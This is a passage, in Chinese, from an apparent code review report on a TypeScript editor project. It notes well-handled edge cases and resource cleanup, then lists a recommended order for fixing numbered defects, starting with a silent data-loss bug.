- `checker.ts`（1567 行）与 `elements.ts`（1458 行）虽为巨型文件，但**数值/边界逻辑质量高于预期**：`classifyPath`（`elements.ts:1042-1107`）对空点集用 `Number.isFinite(info.minX)` 守住了 `Math.min(...[])` 返回 `Infinity` 的陷阱；`parsePathSegments`（`:1012-1015`）同理；`checkChartGeometry`（`checker.ts:1193`）对 `max(...[])` 有 `if (maxV <= 0 || maxH <= 0) continue`。真正的边界缺口在 #1 这类「结构透传」而非算术。
- `createObjectURL`/`revokeObjectURL` 4 处生产使用全部配对（`rasterize.ts:18/34`、`file-save.ts:17/22`、`Editor.tsx:443/449`），无泄漏。
- `http-client.ts:56/73` 的 abort listener 清理是**正确范例**（对比 #5 的漏写）。
- `executor.ts:34/40` 的超时预算、`FEEDBACK_MAX_*`（`:304-306`）的提示词体积上限，都是有意识设计的护栏，非缺陷。

## 建议修复顺序

1. **#1** 立即修（数据静默丢失，且写盘覆盖不可逆）——同时补回归测试。
2. **#6** 紧随 #1（建类型一致性断言，防止下一个字段再被漏掉）。
3. **#2 / #4 / #5** 一个迭代内修（防御缺口，低频但后果重）。
4. **#7** 修正注释 + 导入路径加校验（安全论证与实现对齐）。
5. 其余 P2 择机。
